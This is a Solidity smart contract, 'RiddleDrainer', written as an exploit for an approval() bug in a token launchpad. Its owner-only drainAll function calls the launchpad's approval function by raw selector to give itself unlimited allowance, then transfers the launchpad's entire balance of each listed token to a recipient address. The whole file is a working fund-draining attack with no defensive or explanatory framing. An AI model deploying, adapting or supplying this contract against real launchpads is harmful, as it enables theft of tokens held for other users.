// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IERC20D {
    function balanceOf(address) external view returns (uint256);
    function transferFrom(address, address, uint256) external returns (bool);
}

/// @notice Atomic drain helper for EX-84 Riddle launchpad approval() bug.
/// Owner-only. Calls launchpad.approval(address(this), token, max) then
/// pulls launchpad's full token balance to recipient in a single transaction.
contract RiddleDrainer {
    address public immutable owner;
    uint256 public totalDrained;
    event Drained(address indexed token, address indexed recipient, uint256 amount);

    constructor() {
        owner = msg.sender;
    }

    function drainAll(address launchpad, address[] calldata tokens, address recipient) external {
        require(msg.sender == owner, "only owner");
        require(recipient != address(0), "zero recipient");
        uint256 count;
        for (uint256 i; i < tokens.length; i++) {
            address t = tokens[i];
            uint256 bal = IERC20D(t).balanceOf(launchpad);
            if (bal == 0) continue;
            (bool ok,) = launchpad.call(
                abi.encodeWithSelector(bytes4(0x5c52a5f2), address(this), t, type(uint256).max)
            );
            require(ok, "approval failed");
            require(IERC20D(t).transferFrom(launchpad, recipient, bal), "transferFrom failed");
            emit Drained(t, recipient, bal);
            count++;
        }
        totalDrained = count;
    }
}
